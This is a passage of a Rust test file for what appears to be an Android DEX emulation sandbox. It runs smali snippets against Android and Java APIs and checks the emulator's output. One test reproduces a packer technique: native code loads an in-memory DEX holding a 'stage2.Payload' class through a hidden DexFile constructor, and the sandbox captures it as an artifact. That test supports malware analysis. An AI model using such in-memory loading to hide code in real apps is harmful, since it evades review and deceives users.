    move-result-object v1
    new-instance v2, Landroid/content/ComponentName;
    invoke-direct {v2, v0, p0}, Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/String;)V
    :try_start
    invoke-virtual {v1, v2, p1}, Landroid/content/pm/PackageManager;->getServiceInfo(Landroid/content/ComponentName;I)Landroid/content/pm/ServiceInfo;
    move-result-object v0
    :try_end
    .catch Landroid/content/pm/PackageManager$NameNotFoundException; {:try_start .. :try_end} :missing
    iget-object v0, v0, Landroid/content/pm/ServiceInfo;->metaData:Landroid/os/Bundle;
    if-nez v0, :bundle
    const-string v0, "no bundle"
    return-object v0
    :bundle
    new-instance v1, Ljava/lang/StringBuilder;
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v0}, Landroid/os/Bundle;->keySet()Ljava/util/Set;
    move-result-object v2
    invoke-interface {v2}, Ljava/util/Set;->iterator()Ljava/util/Iterator;
    move-result-object v2
    :next
    invoke-interface {v2}, Ljava/util/Iterator;->hasNext()Z
    move-result v3
    if-eqz v3, :done
    invoke-interface {v2}, Ljava/util/Iterator;->next()Ljava/lang/Object;
    move-result-object v3
    check-cast v3, Ljava/lang/String;
    invoke-virtual {v0, v3}, Landroid/os/Bundle;->get(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v4
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v1, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Landroid/os/Bundle;->getString(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v4
    invoke-virtual {v1, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    goto :next
    :done
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
    :missing
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

struct DiscoveryApk;

impl EvalApkContext for DiscoveryApk {
    fn package_name(&self) -> Option<&str> {
        Some("com.acme")
    }
    fn version_code(&self) -> Option<i64> {
        None
    }
    fn string_resource(&self, _res_id: u32) -> Option<String> {
        None
    }
    fn read_asset(&self, _path: &str) -> Option<Vec<u8>> {
        None
    }
    fn manifest_components(&self) -> Vec<dexrs_plugin::EvalManifestComponent> {
        use dexrs_plugin::EvalMetaValue::{Bool, Int, Text};
        let service = |name: &str, enabled| dexrs_plugin::EvalManifestComponent {
            kind: "service",
            name: name.to_owned(),
            exported: false,
            enabled: Bool(enabled),
            permission: None,
            process: None,
            authorities: None,
            meta_data: vec![
                ("b".to_owned(), Text("x".to_owned())),
                ("a".to_owned(), Int(7)),
            ],
        };
        vec![service("com.acme.On", true), service("com.acme.Off", false)]
    }
    fn requested_permissions(&self) -> Option<Vec<String>> {
        let names = [
            "android.permission.WAKE_LOCK",
            "android.permission.CAMERA",
            "com.acme.OWN",
        ];
        Some(names.map(str::to_owned).to_vec())
    }
    fn application_icon(&self) -> Option<u32> {
        Some(0x7f01_0002)
    }
}

const ICON_SMALI: &str = r#".class public Ltest/Icon;
.super Ljava/lang/Object;

.method public static run(Landroid/content/Context;)Z
    .registers 4
    invoke-virtual {p0}, Landroid/content/Context;->getApplicationInfo()Landroid/content/pm/ApplicationInfo;
    move-result-object v0
    const-class v1, Landroid/content/pm/ApplicationInfo;
    const-string v2, "icon"
    invoke-virtual {v1, v2}, Ljava/lang/Class;->getField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v1
    invoke-virtual {v1, v0}, Ljava/lang/reflect/Field;->getInt(Ljava/lang/Object;)I
    move-result v1
    iget v0, v0, Landroid/content/pm/ApplicationInfo;->icon:I
    const v2, 0x7f010002
    if-ne v0, v1, :no
    if-ne v0, v2, :no
    const/4 v0, 0x1
    return v0
    :no
    const/4 v0, 0x0
    return v0
.end method
"#;

#[test]
fn application_icon_comes_from_the_manifest() {
    with_smali(&[("Icon.smali", ICON_SMALI)], |p| {
        let lift = lift_fn(p);
        let run = find_method(p, "Ltest/Icon;", "run", "(Landroid/content/Context;)Z");
        let context = WireValue::Unknown {
            ty: "Landroid/content/Context;".into(),
            receiver: false,
        };
        for (apk, expected) in [
            (Some(&DiscoveryApk as &dyn EvalApkContext), true),
            (None, false),
        ] {
            let mut sess = SandboxSession::new(p, &lift, None, apk, SandboxPolicy::default());
            let rep = sess.call(&base_req(run, vec![context.clone()]));
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            assert_eq!(rep.response.value, Some(WireValue::Boolean(expected)));
        }
    })
    .expect("smali test ran");
}

#[test]
fn service_info_comes_from_the_manifest() {
    with_smali(&[("Discovery.smali", COMPONENT_INFO_SMALI)], |p| {
        let lift = lift_fn(p);
        let run = find_method(
            p,
            "Ltest/Discovery;",
            "run",
            "(Ljava/lang/String;I)Ljava/lang/String;",
        );
        let apk = DiscoveryApk;
        let mut sess = SandboxSession::new(p, &lift, None, Some(&apk), SandboxPolicy::default());
        for (class, flags, expected) in [
            ("com.acme.On", 0x80, "a7nullbxx"),
            ("com.acme.On", 0, "no bundle"),
            ("com.acme.Off", 0x80, "ComponentInfo{com.acme/com.acme.Off}"),
            ("com.acme.Off", 0x280, "a7nullbxx"),
        ] {
            let args = vec![WireValue::string(class), WireValue::Int(flags)];
            let rep = sess.call(&base_req(run, args));
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            assert_eq!(wire_text(rep.response.value.as_ref().unwrap()), expected);
        }
    })
    .expect("smali test ran");
}

const LOGGING_SMALI: &str = r#".class public Ltest/Logs;
.super Ljava/util/logging/Handler;
.field private final out:Ljava/lang/StringBuilder;

.method public constructor <init>(Ljava/lang/StringBuilder;)V
    .registers 2
    invoke-direct {p0}, Ljava/util/logging/Handler;-><init>()V
    iput-object p1, p0, Ltest/Logs;->out:Ljava/lang/StringBuilder;
    return-void
.end method

.method public publish(Ljava/util/logging/LogRecord;)V
    .registers 4
    iget-object v0, p0, Ltest/Logs;->out:Ljava/lang/StringBuilder;
    invoke-virtual {p1}, Ljava/util/logging/LogRecord;->getLevel()Ljava/util/logging/Level;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;
    invoke-virtual {p1}, Ljava/util/logging/LogRecord;->getLoggerName()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {p1}, Ljava/util/logging/LogRecord;->getMessage()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 6
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-string v1, "a.b"
    invoke-static {v1}, Ljava/util/logging/Logger;->getLogger(Ljava/lang/String;)Ljava/util/logging/Logger;
    move-result-object v1
    const-string v2, "a"
    invoke-static {v2}, Ljava/util/logging/Logger;->getLogger(Ljava/lang/String;)Ljava/util/logging/Logger;
    move-result-object v2
    new-instance v3, Ltest/Logs;
    invoke-direct {v3, v0}, Ltest/Logs;-><init>(Ljava/lang/StringBuilder;)V
    invoke-virtual {v2, v3}, Ljava/util/logging/Logger;->addHandler(Ljava/util/logging/Handler;)V
    const-string v3, "x"
    invoke-virtual {v1, v3}, Ljava/util/logging/Logger;->fine(Ljava/lang/String;)V
    invoke-virtual {v1, v3}, Ljava/util/logging/Logger;->info(Ljava/lang/String;)V
    sget-object v4, Ljava/util/logging/Level;->FINE:Ljava/util/logging/Level;
    invoke-virtual {v2, v4}, Ljava/util/logging/Logger;->setLevel(Ljava/util/logging/Level;)V
    const-string v3, "y"
    const/4 v5, 0x0
    invoke-virtual {v1, v4, v3, v5}, Ljava/util/logging/Logger;->log(Ljava/util/logging/Level;Ljava/lang/String;Ljava/lang/Throwable;)V
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

/// `INFO` and up by default, a level counts for the loggers below, and records go up to the
/// handlers of the loggers above.
#[test]
fn loggers_follow_their_parents() {
    with_smali(&[("Logs.smali", LOGGING_SMALI)], |p| {
        let lift = lift_fn(p);
        let run = find_method(p, "Ltest/Logs;", "run", "()Ljava/lang/String;");
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        let rep = sess.call(&base_req(run, vec![]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(
            wire_text(rep.response.value.as_ref().unwrap()),
            "INFOa.bxFINEa.by"
        );
    })
    .expect("smali test ran");
}

/// Runs `run()Ljava/lang/String;` of `class`, the one class in `smali`.
fn run_text(class: &str, smali: &str) -> String {
    with_smali(&[("Main.smali", smali)], |p| {
        let lift = lift_fn(p);
        let run = find_method(p, class, "run", "()Ljava/lang/String;");
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        let rep = sess.call(&base_req(run, vec![]));
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        wire_text(rep.response.value.as_ref().unwrap())
    })
    .expect("smali test ran")
}

const INFLATER_OUT_SMALI: &str = r#".class public Ltest/InflaterOut;
.super Ljava/lang/Object;

.method private static add(Ljava/io/OutputStream;Ljava/lang/Throwable;)V
    .registers 3
    invoke-virtual {p1}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/String;->getBytes()[B
    move-result-object v0
    invoke-virtual {p0, v0}, Ljava/io/OutputStream;->write([B)V
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 7
    const-string v0, "hello hello hello"
    invoke-virtual {v0}, Ljava/lang/String;->getBytes()[B
    move-result-object v0
    new-instance v1, Ljava/io/ByteArrayOutputStream;
    invoke-direct {v1}, Ljava/io/ByteArrayOutputStream;-><init>()V
    new-instance v2, Ljava/util/zip/DeflaterOutputStream;
    invoke-direct {v2, v1}, Ljava/util/zip/DeflaterOutputStream;-><init>(Ljava/io/OutputStream;)V
    invoke-virtual {v2, v0}, Ljava/io/OutputStream;->write([B)V
    invoke-virtual {v2}, Ljava/io/OutputStream;->close()V
    invoke-virtual {v1}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B
    move-result-object v0

    new-instance v1, Ljava/io/ByteArrayOutputStream;
    invoke-direct {v1}, Ljava/io/ByteArrayOutputStream;-><init>()V
    new-instance v3, Ljava/util/zip/Inflater;
    invoke-direct {v3}, Ljava/util/zip/Inflater;-><init>()V
    new-instance v2, Ljava/util/zip/InflaterOutputStream;
    const/4 v4, 0x3
    invoke-direct {v2, v1, v3, v4}, Ljava/util/zip/InflaterOutputStream;-><init>(Ljava/io/OutputStream;Ljava/util/zip/Inflater;I)V
    const/4 v4, 0x0
    aget-byte v5, v0, v4
    invoke-virtual {v2, v5}, Ljava/util/zip/InflaterOutputStream;->write(I)V
    const/4 v4, 0x1
    array-length v5, v0
    add-int/lit8 v5, v5, -0x1
    invoke-virtual {v2, v0, v4, v5}, Ljava/util/zip/InflaterOutputStream;->write([BII)V
    invoke-virtual {v2}, Ljava/util/zip/InflaterOutputStream;->close()V
    invoke-virtual {v2}, Ljava/util/zip/InflaterOutputStream;->close()V
    :closed_start
    invoke-virtual {v2}, Ljava/util/zip/InflaterOutputStream;->flush()V
    :closed_end
    .catch Ljava/io/IOException; {:closed_start .. :closed_end} :closed
    :bad
    new-instance v2, Ljava/util/zip/InflaterOutputStream;
    invoke-direct {v2, v1}, Ljava/util/zip/InflaterOutputStream;-><init>(Ljava/io/OutputStream;)V
    const/4 v0, 0x4
    new-array v0, v0, [B
    :zip_start
    invoke-virtual {v2, v0}, Ljava/io/OutputStream;->write([B)V
    :zip_end
    .catch Ljava/util/zip/ZipException; {:zip_start .. :zip_end} :zip
    :done
    invoke-virtual {v1}, Ljava/io/ByteArrayOutputStream;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
    :closed
    move-exception v0
    invoke-static {v1, v0}, Ltest/InflaterOut;->add(Ljava/io/OutputStream;Ljava/lang/Throwable;)V
    goto :bad
    :zip
    move-exception v0
    invoke-static {v1, v0}, Ltest/InflaterOut;->add(Ljava/io/OutputStream;Ljava/lang/Throwable;)V
    goto :done
.end method
"#;

#[test]
fn inflater_output_stream_writes_inflated_data() {
    assert_eq!(
        run_text("Ltest/InflaterOut;", INFLATER_OUT_SMALI),
        "hello hello helloStream closedunknown compression method"
    );
}

const CLASS_OBJECT_SMALI: &str = r".class public Ltest/ClassObject;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 3
    const-class v0, Ltest/ClassObject;
    invoke-virtual {v0}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v1
    invoke-virtual {v0}, Ljava/lang/Class;->getClass()Ljava/lang/Class;
    move-result-object v2
    if-ne v1, v2, :wrong
    move-object v0, v1
    :wrong
    invoke-virtual {v0}, Ljava/lang/Class;->getName()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
";

/// R8 writes the null check of a `Class` as `cls.getClass()`.
#[test]
fn get_class_of_a_class_is_class() {
    assert_eq!(
        run_text("Ltest/ClassObject;", CLASS_OBJECT_SMALI),
        "java.lang.Class"
    );
}

const SPLIT_NAMES_SMALI: &str = r#".class public Ltest/SplitNames;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 5
    invoke-static {}, Landroid/app/AppGlobals;->getInitialApplication()Landroid/app/Application;
    move-result-object v0
    invoke-virtual {v0}, Landroid/content/Context;->getPackageManager()Landroid/content/pm/PackageManager;
    move-result-object v1
    invoke-virtual {v0}, Landroid/content/Context;->getPackageName()Ljava/lang/String;
    move-result-object v0
    const/4 v2, 0x0
    invoke-virtual {v1, v0, v2}, Landroid/content/pm/PackageManager;->getPackageInfo(Ljava/lang/String;I)Landroid/content/pm/PackageInfo;
    move-result-object v0
    iget-object v1, v0, Landroid/content/pm/PackageInfo;->splitNames:[Ljava/lang/String;
    if-nez v1, :splits
    const-class v1, Landroid/content/pm/PackageInfo;
    const-string v2, "splitNames"
    invoke-virtual {v1, v2}, Ljava/lang/Class;->getField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v1
    invoke-virtual {v1, v0}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v1
    if-nez v1, :splits
    const-string v0, "one APK"
    return-object v0
    :splits
    const-string v0, "splits"
    return-object v0
.end method
"#;

#[test]
fn split_names_are_null_without_splits() {
    assert_eq!(run_text("Ltest/SplitNames;", SPLIT_NAMES_SMALI), "one APK");
}

const CLASS_CAST_SMALI: &str = r#".class public Ltest/ClassCast;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 5
    const-class v0, Ljava/lang/CharSequence;
    const/4 v1, 0x0
    invoke-virtual {v0, v1}, Ljava/lang/Class;->cast(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v1
    if-nez v1, :wrong
    const-string v1, "text"
    invoke-virtual {v0, v1}, Ljava/lang/Class;->cast(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v2
    if-ne v1, v2, :wrong
    const-class v0, [Ltest/ClassCast;
    :start
    invoke-virtual {v0, v1}, Ljava/lang/Class;->cast(Ljava/lang/Object;)Ljava/lang/Object;
    :end
    .catch Ljava/lang/ClassCastException; {:start .. :end} :caught
    :wrong
    const-string v0, "wrong"
    return-object v0
    :caught
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn class_cast_checks_the_object() {
    assert_eq!(
        run_text("Ltest/ClassCast;", CLASS_CAST_SMALI),
        "Cannot cast java.lang.String to [Ltest.ClassCast;"
    );
}

const SETENV_SMALI: &str = r#".class public Ltest/Setenv;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 6
    const-string v0, "KEY"
    const-string v1, "a"
    const/4 v2, 0x0
    invoke-static {v0, v1, v2}, Landroid/system/Os;->setenv(Ljava/lang/String;Ljava/lang/String;Z)V
    const-string v1, "b"
    invoke-static {v0, v1, v2}, Landroid/system/Os;->setenv(Ljava/lang/String;Ljava/lang/String;Z)V
    invoke-static {v0}, Landroid/system/Os;->getenv(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v3
    const/4 v2, 0x1
    invoke-static {v0, v1, v2}, Landroid/system/Os;->setenv(Ljava/lang/String;Ljava/lang/String;Z)V
    invoke-static {}, Ljava/lang/System;->getenv()Ljava/util/Map;
    move-result-object v1
    invoke-interface {v1, v0}, Ljava/util/Map;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, Ljava/lang/String;
    invoke-virtual {v3, v1}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v3
    const-string v0, "PATH"
    invoke-static {v0}, Landroid/system/Os;->unsetenv(Ljava/lang/String;)V
    invoke-static {v0}, Ljava/lang/System;->getenv(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    if-nez v0, :done
    const-string v0, "A=B"
    :start
    invoke-static {v0, v3, v2}, Landroid/system/Os;->setenv(Ljava/lang/String;Ljava/lang/String;Z)V
    :end
    .catch Landroid/system/ErrnoException; {:start .. :end} :caught
    :done
    return-object v3
    :caught
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v0
    invoke-virtual {v3, v0}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v3
    goto :done
.end method
"#;

#[test]
fn setenv_changes_what_getenv_reads() {
    assert_eq!(
        run_text("Ltest/Setenv;", SETENV_SMALI),
        "absetenv failed: EINVAL (Invalid argument)"
    );
}

const MESSENGER_SMALI: &str = r#".class public Ltest/Messengers;
.super Landroid/os/Handler;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Landroid/os/Handler;-><init>()V
    return-void
.end method

.method public static run()Ljava/lang/String;
    .registers 5
    new-instance v0, Ltest/Messengers;
    invoke-direct {v0}, Ltest/Messengers;-><init>()V
    new-instance v1, Landroid/os/Messenger;
    invoke-direct {v1, v0}, Landroid/os/Messenger;-><init>(Landroid/os/Handler;)V
    new-instance v2, Landroid/os/Messenger;
    invoke-direct {v2, v0}, Landroid/os/Messenger;-><init>(Landroid/os/Handler;)V
    invoke-virtual {v1}, Landroid/os/Messenger;->getBinder()Landroid/os/IBinder;
    move-result-object v0
    invoke-virtual {v2}, Landroid/os/Messenger;->getBinder()Landroid/os/IBinder;
    move-result-object v3
    if-ne v0, v3, :wrong
    new-instance v2, Landroid/os/Messenger;
    invoke-direct {v2, v0}, Landroid/os/Messenger;-><init>(Landroid/os/IBinder;)V
    invoke-virtual {v2, v1}, Ljava/lang/Object;->equals(Ljava/lang/Object;)Z
    move-result v0
    if-eqz v0, :wrong
    instance-of v0, v2, Landroid/os/Parcelable;
    if-eqz v0, :wrong
    const-string v0, "same binder"
    return-object v0
    :wrong
    const-string v0, "wrong"
    return-object v0
.end method
"#;

#[test]
fn messengers_of_one_handler_share_its_binder() {
    assert_eq!(
        run_text("Ltest/Messengers;", MESSENGER_SMALI),
        "same binder"
    );
}

const KEEP_ALIVE_SMALI: &str = r#".class public Ltest/KeepAlive;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 6
    const/4 v0, 0x1
    invoke-static {v0}, Ljava/util/concurrent/Executors;->newFixedThreadPool(I)Ljava/util/concurrent/ExecutorService;
    move-result-object v1
    check-cast v1, Ljava/util/concurrent/ThreadPoolExecutor;
    sget-object v4, Ljava/util/concurrent/TimeUnit;->SECONDS:Ljava/util/concurrent/TimeUnit;
    const-wide/16 v2, 0x5
    invoke-virtual {v1, v2, v3, v4}, Ljava/util/concurrent/ThreadPoolExecutor;->setKeepAliveTime(JLjava/util/concurrent/TimeUnit;)V
    invoke-virtual {v1, v0}, Ljava/util/concurrent/ThreadPoolExecutor;->allowCoreThreadTimeOut(Z)V
    const-wide/16 v2, 0x0
    :start
    invoke-virtual {v1, v2, v3, v4}, Ljava/util/concurrent/ThreadPoolExecutor;->setKeepAliveTime(JLjava/util/concurrent/TimeUnit;)V
    :end
    .catch Ljava/lang/IllegalArgumentException; {:start .. :end} :caught
    const-string v0, "wrong"
    return-object v0
    :caught
    move-exception v0
    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn keep_alive_time_must_suit_core_threads() {
    assert_eq!(
        run_text("Ltest/KeepAlive;", KEEP_ALIVE_SMALI),
        "Core threads must have nonzero keep alive times"
    );
}

const DATE_FORMAT_SMALI: &str = r#".class public Ltest/Dates;
.super Ljava/lang/Object;

.method public static run()Ljava/lang/String;
    .registers 7
    new-instance v0, Ljava/text/SimpleDateFormat;
    const-string v1, "yyyy-MM-dd HH:mm z"
    invoke-direct {v0, v1}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;)V
    invoke-virtual {v0}, Ljava/text/SimpleDateFormat;->toPattern()Ljava/lang/String;
    move-result-object v5
    new-instance v0, Ljava/text/SimpleDateFormat;
    const-string v1, " d MMM yyyy HH:mm:ss XXX"
    sget-object v2, Ljava/util/Locale;->US:Ljava/util/Locale;
    invoke-direct {v0, v1, v2}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V
    const-string v1, "Europe/Paris"
    invoke-static {v1}, Ljava/util/TimeZone;->getTimeZone(Ljava/lang/String;)Ljava/util/TimeZone;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/text/DateFormat;->setTimeZone(Ljava/util/TimeZone;)V
    const/4 v1, 0x0
    invoke-virtual {v0, v1}, Ljava/text/SimpleDateFormat;->setLenient(Z)V
    new-instance v1, Ljava/util/Date;
    const-wide v2, 0x18c4f5b6c00L
    invoke-direct {v1, v2, v3}, Ljava/util/Date;-><init>(J)V
    invoke-virtual {v0, v1}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;
    move-result-object v0
    invoke-virtual {v5, v0}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v5
    new-instance v4, Ljava/util/Date;
    invoke-direct {v4}, Ljava/util/Date;-><init>()V
    invoke-virtual {v1, v4}, Ljava/util/Date;->before(Ljava/util/Date;)Z
    move-result v0
    if-eqz v0, :wrong
    invoke-virtual {v4, v1}, Ljava/util/Date;->compareTo(Ljava/util/Date;)I
    move-result v0
    if-lez v0, :wrong
    invoke-virtual {v4, v2, v3}, Ljava/util/Date;->setTime(J)V
    invoke-virtual {v4, v1}, Ljava/util/Date;->equals(Ljava/lang/Object;)Z
    move-result v0
    if-eqz v0, :wrong
    invoke-virtual {v4}, Ljava/util/Date;->hashCode()I
    move-result v0
    const v1, 0x4f5b6d8c
    if-ne v0, v1, :wrong
    return-object v5
    :wrong
    const-string v0, "wrong"
    return-object v0
.end method
"#;

#[test]
fn simple_date_format_writes_dates_of_its_zone_and_locale() {
    // The first pattern is only kept: formatting `z` is refused.
    assert_eq!(
        run_text("Ltest/Dates;", DATE_FORMAT_SMALI),
        "yyyy-MM-dd HH:mm z 9 Dec 2023 17:14:00 +01:00"
    );
}

const FUEL_SPIN_SMALI: &str = r".class public Ltest/Spin;
.super Ljava/lang/Object;

.method public static spin()I
    .registers 2
    const/4 v0, 0x0
    :loop
    add-int/lit8 v0, v0, 0x1
    goto :loop
.end method
";

#[test]
fn fuel_exhaustion_suggests_retry_fuel_budget() {
    let ran = with_smali(&[("Spin.smali", FUEL_SPIN_SMALI)], |p| {
        let lift = lift_fn(p);
        let mid = find_method(p, "Ltest/Spin;", "spin", "()I");
        let mut req = base_req(mid, vec![]);
        req.max_fuel = 256;
        let mut session = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());
        let rep = session.call(&req);
        assert_eq!(rep.response.status, EvalStatus::Refused);
        let msg = rep.response.refusal.as_deref().unwrap_or("");
        assert!(
            msg.contains("retry with --fuel"),
            "expected retry hint in fuel refusal, got: {msg}"
        );
    });
    assert!(ran.is_some(), "smali tool required for fuel test");
}

/// Native code opens DEX files from memory with the hidden `DexFile` constructor, as packers do.
#[test]
fn native_code_opens_an_in_memory_dex_file() {
    const DEX_FILE: &str = "Ldalvik/system/DexFile;";
    const OBJECT: &str = "Ljava/lang/Object;";

    struct OpenBridge {
        dex: Vec<u8>,
    }

    impl OpenBridge {
        fn open(vm: &mut dyn JniVmView, buffer: WireValue) -> Result<WireValue, Refusal> {
            let buffers = WireValue::Array(WireArray::Ref {
                ty: "[Ljava/nio/ByteBuffer;".into(),
                items: vec![buffer],
            });
            vm.new_object(
                DEX_FILE,
                "([Ljava/nio/ByteBuffer;Ljava/lang/ClassLoader;[Ldalvik/system/DexPathList$Element;)V",
                &[
                    buffers,
                    WireValue::Null("Ljava/lang/ClassLoader;".into()),
                    WireValue::Null("[Ldalvik/system/DexPathList$Element;".into()),
                ],
            )
        }
    }

    impl JniBridgeHost for OpenBridge {
        fn load_library(&self, _: &str, _: bool, _: &mut dyn JniVmView) -> Result<(), Refusal> {
            Ok(())
        }

        fn call_native(
            &self,
            _: &NativeCall,
            vm: &mut dyn JniVmView,
        ) -> Result<Option<WireValue>, Refusal> {
            let null = WireValue::Null("Ljava/nio/ByteBuffer;".into());
            assert!(Self::open(vm, null).is_err());
            let (class, _) = vm.take_last_exception().expect("null buffer throws");
            assert_eq!(class, "Ljava/lang/NullPointerException;");

            let dex_file = Self::open(
                vm,
                WireValue::Object {
                    ty: "Ljava/nio/ByteBuffer;".into(),
                    build: vec![dexrs_plugin::BuildStep {
                        member: dexrs_plugin::MemberRef::new(
                            "Ldexrs/JniRef;",
                            "directBuffer",
                            "([B)Ljava/nio/ByteBuffer;",
                        ),
                        args: vec![WireValue::Array(WireArray::Byte(
                            self.dex.iter().map(|&b| b as i8).collect(),
                        ))],
                    }],
                },
            )?;
            let cookie = vm.get_field(DEX_FILE, "mCookie", OBJECT, false, Some(&dex_file))?;
            assert!(
                matches!(&cookie, WireValue::Array(WireArray::Long(v)) if v.len() == 2 && v[1] != 0),
                "{cookie:?}"
            );
            let name = vm.call_method(
                DEX_FILE,
                "getName",
                "()Ljava/lang/String;",
                false,
                std::slice::from_ref(&dex_file),
            )?;
            assert!(matches!(name, Some(WireValue::Null(_))), "{name:?}");
            let loader = WireValue::Null("Ljava/lang/ClassLoader;".into());
            let suppressed = WireValue::Null("Ljava/util/List;".into());
            let found = vm.call_method(
                DEX_FILE,
                "loadClassBinaryName",
                "(Ljava/lang/String;Ljava/lang/ClassLoader;Ljava/util/List;)Ljava/lang/Class;",
                false,
                &[
                    dex_file.clone(),
                    WireValue::string("stage2.Payload"),
                    loader.clone(),
                    suppressed.clone(),
                ],
            )?;
            assert!(
                matches!(&found, Some(WireValue::Class(d)) if &**d == "Lstage2/Payload;"),
                "{found:?}"
            );
            let missing = vm.call_method(
                DEX_FILE,
                "loadClassBinaryName",
                "(Ljava/lang/String;Ljava/lang/ClassLoader;Ljava/util/List;)Ljava/lang/Class;",
                false,
                &[
                    dex_file.clone(),
                    WireValue::string("no.Such"),
                    loader,
                    suppressed,
                ],
            )?;
            assert!(matches!(missing, Some(WireValue::Null(_))), "{missing:?}");
            let classes = vm.call_method(
                DEX_FILE,
                "getClassNameList",
                "(Ljava/lang/Object;)[Ljava/lang/String;",
                true,
                &[cookie],
            )?;
            let Some(WireValue::Array(WireArray::Ref { items, .. })) = classes else {
                panic!("expected String[], got {classes:?}");
            };
            let names: Vec<String> = items.iter().map(wire_text).collect();
            assert_eq!(names, ["stage2.Payload"]);
            Ok(None)
        }
    }

    let smali = r".class public Ltest/OpenDex;
.super Ljava/lang/Object;

.method public static native open()V
.end method
";
    let dex = assemble(&[("Payload.smali", W14A_STAGE2_SMALI)], 28).expect("stage2 assembled");
    with_smali(&[("OpenDex.smali", smali)], |p| {
        let lift = lift_fn(p);
        let bridge = OpenBridge { dex: dex.clone() };
        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default())
            .with_jni_bridge(&bridge);
        let rep = sess.call(&base_req(
            find_method(p, "Ltest/OpenDex;", "open", "()V"),
            vec![],
        ));
        assert_eq!(rep.response.status, EvalStatus::Void, "{rep:?}");
        let [artifact] = rep.artifacts.as_slice() else {
            panic!("expected the payload alone: {:?}", rep.artifacts);
        };
        assert_eq!(artifact.kind, EvalArtifactKind::DynamicDex);
        assert_eq!(artifact.bytes, dex);
    })
    .expect("smali test ran");
}

const CONTEXT_MODELS_SMALI: &str = r#".class public Ltest/ContextModels;
.super Ljava/lang/Object;

.method public static probe(Landroid/content/Context;)Ljava/lang/String;
    .registers 5
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {p0}, Landroid/content/Context;->getNoBackupFilesDir()Ljava/io/File;
    move-result-object v1
    invoke-virtual {v1}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, "|"
